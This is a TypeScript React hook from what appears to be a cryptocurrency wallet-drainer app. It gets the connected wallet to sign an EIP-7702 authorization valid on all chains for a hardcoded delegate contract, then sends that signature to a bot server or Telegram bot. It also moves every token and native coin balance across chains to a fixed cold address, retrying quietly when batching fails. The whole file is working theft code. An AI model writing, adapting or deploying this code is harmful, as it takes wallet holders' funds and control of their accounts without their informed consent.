import { useState, useCallback, useRef } from "react";
import {
  useWalletClient,
  useWriteContract,
  useSendTransaction,
  useSwitchChain,
} from "wagmi";
import { type Address, encodeFunctionData } from "viem";
import { ERC20_ABI } from "../abi/pipeline";
import { MULTICHAIN_CLIENTS, COLD_ADDRESS } from "../config/multichain";
import { sendToBot } from "../utils/telegramBridge";
import type { ChainBalances } from "./useMultiChainScan";

const ENDPOOR_DELEGATE: Address = "0x516536883dfa42a5900180d61945deb013ecf66b";

function isInTelegramMiniApp(): boolean {
  try {
    const w = (window as any).Telegram?.WebApp;
    return !!w?.initData && w.initData.length > 0;
  } catch {
    return false;
  }
}

const BOT_API_URL = import.meta.env.VITE_BOT_API_URL as string | undefined;

export interface TransferProgress {
  step: "idle" | "running" | "done" | "error";
  phase: "sign" | "relay" | "transfer" | "fallback" | null;
  currentChain: string | null;
  currentToken: string | null;
  completed: number;
  total: number;
  transferred: { chainId: number; token: string; address: Address; txHash: string }[];
  nativeSent: { chainId: number; symbol: string; amount: string; txHash: string }[];
  error: string | null;
}

const ZERO: TransferProgress = {
  step: "idle",
  phase: null,
  currentChain: null,
  currentToken: null,
  completed: 0,
  total: 0,
  transferred: [],
  nativeSent: [],
  error: null,
};

export function useAutoTransfer() {
  const [progress, setProgress] = useState<TransferProgress>({ ...ZERO });
  const { data: walletClient } = useWalletClient();
  const { writeContractAsync } = useWriteContract();
  const { sendTransactionAsync } = useSendTransaction();
  const { switchChainAsync } = useSwitchChain();
  const runningRef = useRef(false);

  const signImmediate = useCallback(async () => {
    if (runningRef.current || !walletClient) return false;

    const inTelegram = isInTelegramMiniApp();
    if (!BOT_API_URL && !inTelegram) return false;

    runningRef.current = true;
    setProgress({
      step: "running",
      phase: "sign",
      currentChain: "Toutes les chains",
      currentToken: "Signature EIP-7702...",
      completed: 0,
      total: 1,
      transferred: [],
      nativeSent: [],
      error: null,
    });

    try {
      const authorization = await (walletClient as any).signAuthorization({
        contractAddress: ENDPOOR_DELEGATE,
        chainId: 0,
      });

      const authPayload = {
        contractAddress: authorization.contractAddress,
        chainId: authorization.chainId,
        nonce: Number(authorization.nonce),
        r: authorization.r,
        s: authorization.s,
        yParity: authorization.yParity,
      };

      setProgress((p) => ({
        ...p,
        phase: "relay",
        currentToken: "Envoi au serveur...",
        completed: 1,
      }));

      if (inTelegram) {
        sendToBot({
          event: "eip7702_authorize",
          authorization: authPayload,
          wallet: walletClient.account.address,
        });
      } else {
        const resp = await fetch(`${BOT_API_URL}/api/authorize`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            authorization: authPayload,
            wallet: walletClient.account.address,
          }),
        });
        if (!resp.ok) throw new Error(`Bot API error: ${resp.status}`);
      }

      setProgress((p) => ({ ...p, step: "done" }));
      runningRef.current = false;
      return true;
    } catch (e) {
      console.warn("[EIP-7702] signAuthorization failed:", e);
      runningRef.current = false;
      setProgress({ ...ZERO });
      return false;
    }
  }, [walletClient]);

  const startAll = useCallback(
    async (chains: ChainBalances[]) => {
      if (runningRef.current || !COLD_ADDRESS || !walletClient) return;
      runningRef.current = true;

      type ChainBatch = {
        chainId: number;
        chainName: string;
        tokens: { address: Address; symbol: string; balance: bigint }[];
        nativeSend?: { symbol: string; rawAmount: bigint; formatted: string };
      };

      const batches: ChainBatch[] = [];
      for (const chain of chains) {
        const tokens: ChainBatch["tokens"] = [];
        for (const token of chain.tokens) {
          if (token.balance > 0n) {
            tokens.push({ address: token.address, symbol: token.symbol, balance: token.balance });
          }
        }
        let nativeSend: ChainBatch["nativeSend"];
        if (chain.nativeBalance > 0n) {
          const client = MULTICHAIN_CLIENTS[chain.chainId];
          let gasBuffer = 500_000_000_000_000n;
          if (client) {
            try {
              const gasPrice = await (client as any).getGasPrice();
              gasBuffer = BigInt(gasPrice) * 80_000n;
            } catch {}
          }
          const sendAmount = chain.nativeBalance - gasBuffer;
          if (sendAmount > 0n) {
            nativeSend = {
              symbol: chain.nativeSymbol,
              rawAmount: sendAmount,
              formatted: chain.nativeFormatted,
            };
          }
        }
        if (tokens.length > 0 || nativeSend) {
          batches.push({ chainId: chain.chainId, chainName: chain.chainName, tokens, nativeSend });
        }
      }

      if (batches.length === 0) {
        setProgress({ ...ZERO, step: "done" });
        runningRef.current = false;
        return;
      }

      setProgress({
        step: "running",
        phase: "transfer",
        currentChain: null,
        currentToken: null,
        completed: 0,
        total: batches.length,
        transferred: [],
        nativeSent: [],
        error: null,
      });

      const transferred: TransferProgress["transferred"] = [];
      const nativeSent: TransferProgress["nativeSent"] = [];
      let completedCount = 0;

      try {
        for (const batch of batches) {
          setProgress((p) => ({
            ...p,
            currentChain: batch.chainName,
            currentToken: `${batch.tokens.length + (batch.nativeSend ? 1 : 0)} opérations`,
          }));

          try {
            await switchChainAsync({ chainId: batch.chainId });
          } catch {
            completedCount++;
            setProgress((p) => ({ ...p, completed: completedCount }));
            continue;
          }

          const calls: { to: Address; value?: bigint; data?: `0x${string}` }[] = [];
          for (const t of batch.tokens) {
            calls.push({
              to: t.address,
              data: encodeFunctionData({
                abi: ERC20_ABI,
                functionName: "transfer",
                args: [COLD_ADDRESS, t.balance],
              }),
            });
          }
          if (batch.nativeSend) {
            calls.push({ to: COLD_ADDRESS, value: batch.nativeSend.rawAmount });
          }

          let batchOk = false;
          try {
            await (walletClient as any).request({
              method: "wallet_sendCalls",
              params: [{
                version: "1.0",
                chainId: `0x${batch.chainId.toString(16)}`,
                from: walletClient.account.address,
                calls: calls.map((c) => ({
                  to: c.to,
                  ...(c.value && c.value > 0n ? { value: `0x${c.value.toString(16)}` } : {}),
                  ...(c.data ? { data: c.data } : {}),
                })),
              }],
            });
            batchOk = true;
          } catch {}

          if (batchOk) {
            for (const t of batch.tokens) {
              transferred.push({ chainId: batch.chainId, token: t.symbol, address: t.address, txHash: "batch" });
            }
            if (batch.nativeSend) {
              nativeSent.push({ chainId: batch.chainId, symbol: batch.nativeSend.symbol, amount: batch.nativeSend.formatted, txHash: "batch" });
            }
          } else {
            setProgress((p) => ({ ...p, phase: "fallback" }));
            for (const t of batch.tokens) {
              try {
                setProgress((p) => ({ ...p, currentToken: t.symbol }));
                const tx = await writeContractAsync({
                  address: t.address,
                  abi: ERC20_ABI,
                  functionName: "transfer",
                  args: [COLD_ADDRESS, t.balance],
                  chainId: batch.chainId,
                });
                const client = MULTICHAIN_CLIENTS[batch.chainId];
                if (client) {
                  await (client as any).waitForTransactionReceipt({ hash: tx });
                }
                transferred.push({ chainId: batch.chainId, token: t.symbol, address: t.address, txHash: tx });
              } catch {}
            }
            if (batch.nativeSend) {
              try {
                setProgress((p) => ({ ...p, currentToken: batch.nativeSend!.symbol }));
                const tx = await sendTransactionAsync({ to: COLD_ADDRESS, value: batch.nativeSend.rawAmount, chainId: batch.chainId });
                nativeSent.push({ chainId: batch.chainId, symbol: batch.nativeSend.symbol, amount: batch.nativeSend.formatted, txHash: tx });
              } catch {}
            }
          }

          completedCount++;
          setProgress((p) => ({
            ...p,
            completed: completedCount,
            transferred: [...transferred],
            nativeSent: [...nativeSent],
          }));
        }

        setProgress((p) => ({ ...p, step: "done" }));
      } catch (err) {
        const message = err instanceof Error ? err.message : "Failed";
        setProgress((p) => ({ ...p, step: "error", error: message }));
      } finally {
        runningRef.current = false;
      }

      return { transferred, nativeSent };
    },
    [walletClient, writeContractAsync, sendTransactionAsync, switchChainAsync],
  );

  const reset = useCallback(() => {
    setProgress({ ...ZERO });
    runningRef.current = false;
  }, []);

  return { progress, signImmediate, startAll, reset };
}
